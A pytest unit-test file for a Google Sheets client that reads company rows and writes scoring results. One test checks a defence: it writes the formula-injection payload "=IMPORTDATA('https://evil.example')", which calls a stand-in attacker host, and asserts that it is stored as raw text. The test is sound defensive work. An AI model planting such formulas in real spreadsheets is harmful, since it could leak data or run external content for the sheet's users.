"""Offline unit tests for the Google Sheets client using an in-memory fake worksheet."""

import json
import re
from typing import Any

import pytest
from gspread.utils import ValueInputOption

from app.sheets.client import (
    MAX_CELL_LENGTH,
    OUTPUT_COLUMNS,
    SheetClient,
    SheetError,
    SheetRowUpdate,
    SheetSchemaError,
    format_evidence_for_sheet,
    parse_service_account_json,
)

_CELL_REF_RE = re.compile(r"^([A-Z]+)(\d+)$")


def _col_letters_to_index(letters: str) -> int:
    result = 0
    for ch in letters:
        result = result * 26 + (ord(ch) - ord("A") + 1)
    return result - 1


class FakeWorksheet:
    """Minimal in-memory stand-in for gspread.Worksheet recording API calls."""

    def __init__(self, rows: list[list[str]]) -> None:
        self.rows: list[list[str]] = [list(r) for r in rows]
        self.read_calls: int = 0
        self.write_calls: list[tuple[list[dict[str, Any]], ValueInputOption | None]] = []

    def get_all_values(self) -> list[list[str]]:
        self.read_calls += 1
        return [list(r) for r in self.rows]

    def batch_update(
        self,
        data: list[dict[str, Any]],
        *,
        value_input_option: ValueInputOption | None = None,
    ) -> dict[str, Any]:
        self.write_calls.append((data, value_input_option))
        for item in data:
            match = _CELL_REF_RE.match(item["range"])
            assert match is not None, f"Unexpected range format: {item['range']}"
            col_idx = _col_letters_to_index(match.group(1))
            row_idx = int(match.group(2)) - 1
            while len(self.rows) <= row_idx:
                self.rows.append([])
            while len(self.rows[row_idx]) <= col_idx:
                self.rows[row_idx].append("")
            self.rows[row_idx][col_idx] = item["values"][0][0]
        return {"totalUpdatedCells": len(data)}


def test_read_input_rows_uses_headers_not_positions_and_skips_blanks() -> None:
    ws = FakeWorksheet(
        [
            ["Notes", "Website", "Company Name"],
            ["vip", "https://www.acme.com/home", "Acme Corp"],
            ["", "", ""],
            ["no site", "", "Beta Ops"],
        ]
    )
    client = SheetClient(ws)

    rows = client.read_input_rows()

    assert ws.read_calls == 1
    assert len(rows) == 2
    assert rows[0].row_number == 2
    assert rows[0].company_key == "acme.com"
    assert rows[0].company_name == "Acme Corp"
    assert rows[0].website == "https://www.acme.com/home"

    assert rows[1].row_number == 4
    assert rows[1].company_key == "name:beta-ops"
    assert rows[1].website is None


def test_read_input_rows_raises_when_company_name_header_missing() -> None:
    ws = FakeWorksheet([["Company", "URL"], ["Acme", "https://acme.com"]])
    client = SheetClient(ws)

    with pytest.raises(SheetSchemaError, match="company_name"):
        client.read_input_rows()


def test_read_input_rows_enforces_max_rows_limit() -> None:
    ws = FakeWorksheet(
        [
            ["company_name", "website"],
            ["One", "https://one.example"],
            ["Two", "https://two.example"],
            ["Three", "https://three.example"],
        ]
    )
    client = SheetClient(ws, max_rows=2)

    rows = client.read_input_rows()

    assert [r.company_name for r in rows] == ["One", "Two"]


def test_batch_write_refinds_rows_after_sort_insert_and_preserves_user_columns() -> None:
    ws = FakeWorksheet(
        [
            ["company_name", "website", "status", "user_notes", "fit"],
            ["Acme", "https://acme.com", "pending", "keep me", ""],
            ["Beta", "https://beta.com", "pending", "also keep", ""],
        ]
    )
    client = SheetClient(ws)
    _ = client.read_input_rows()

    # Simulate a user inserting a row at the top and reordering Acme & Beta.
    ws.rows = [
        ["company_name", "website", "status", "user_notes", "fit"],
        ["NewCo", "https://newco.com", "pending", "new note", ""],
        ["Beta", "https://beta.com", "pending", "also keep", ""],
        ["Acme", "https://acme.com", "pending", "keep me", ""],
    ]

    report = client.batch_write_results(
        [
            SheetRowUpdate(
                company_key="acme.com",
                status="done",
                fit="fit",
                score=80,
                confidence=0.65,
                reasoning="=IMPORTDATA('https://evil.example')",
                evidence='[signal:1] Quote — "manual work"',
                follow_up_question="How many ops staff?",
                last_updated="2026-12-30T12:00:00Z",
                error="",
            ),
            SheetRowUpdate(company_key="deleted.example", status="done"),
        ]
    )

    assert report.updated_keys == ["acme.com"]
    assert report.missing_keys == ["deleted.example"]
    assert report.rows_written == 1
    assert set(report.headers_added) == set(OUTPUT_COLUMNS) - {"status", "fit"}

    # Every write must use RAW to neutralize formula injection.
    assert len(ws.write_calls) == 2  # 1 header batch + 1 value batch
    assert all(opt == ValueInputOption.raw for _, opt in ws.write_calls)

    headers = ws.rows[0]
    acme_row = ws.rows[3]
    beta_row = ws.rows[2]
    assert acme_row[headers.index("user_notes")] == "keep me"
    assert acme_row[headers.index("status")] == "done"
    assert acme_row[headers.index("fit")] == "fit"
    assert acme_row[headers.index("score")] == "80"
    assert acme_row[headers.index("reasoning")] == "=IMPORTDATA('https://evil.example')"
    # Beta row must be untouched.
    assert beta_row[headers.index("status")] == "pending"
    assert beta_row[headers.index("user_notes")] == "also keep"


def test_batch_write_updates_duplicate_company_keys_and_reports_them() -> None:
    ws = FakeWorksheet(
        [
            ["company_name", "website", *OUTPUT_COLUMNS],
            ["Acme", "https://acme.com", "", "", "", "", "", "", "", "", ""],
            ["Acme", "https://www.acme.com", "", "", "", "", "", "", "", "", ""],
        ]
    )
    client = SheetClient(ws)

    report = client.batch_write_results([SheetRowUpdate(company_key="acme.com", status="done")])

    assert report.duplicate_keys == ["acme.com"]
    assert report.rows_written == 2
    assert ws.rows[1][2] == "done"
    assert ws.rows[2][2] == "done"
    assert len(ws.write_calls) == 1
    assert ws.write_calls[0][1] == ValueInputOption.raw


def test_batch_write_truncates_oversized_cells() -> None:
    ws = FakeWorksheet([["company_name", "website", *OUTPUT_COLUMNS], ["Acme", "https://acme.com"]])
    client = SheetClient(ws)

    client.batch_write_results(
        [SheetRowUpdate(company_key="acme.com", status="done", reasoning="x" * 60_000)]
    )

    reasoning_idx = ws.rows[0].index("reasoning")
    assert len(ws.rows[1][reasoning_idx]) <= MAX_CELL_LENGTH
    assert ws.rows[1][reasoning_idx].endswith("... [truncated]")


def test_parse_service_account_json_validates_and_normalizes_newlines() -> None:
    raw_payload = {
        "type": "service_account",
        "client_email": "bot@example-project.iam.gserviceaccount.com",
        "private_key": "LINE1\\nLINE2",
        "token_uri": "https://oauth2.googleapis.com/token",
    }
    parsed = parse_service_account_json(json.dumps(raw_payload))
    assert parsed["private_key"] == "LINE1\nLINE2"

    with pytest.raises(SheetError, match="not valid JSON"):
        parse_service_account_json("{not-json")

    with pytest.raises(SheetError, match="private_key"):
        parse_service_account_json(json.dumps({"type": "service_account"}))


def test_format_evidence_for_sheet() -> None:
    formatted = format_evidence_for_sheet(
        [
            {"claim": "Hiring ops analysts", "signal_id": 7, "quote": "3 open ops roles"},
            {"claim": "Growing fast", "quote": ""},
        ]
    )
    assert formatted == '[signal:7] Hiring ops analysts — "3 open ops roles"\nGrowing fast'
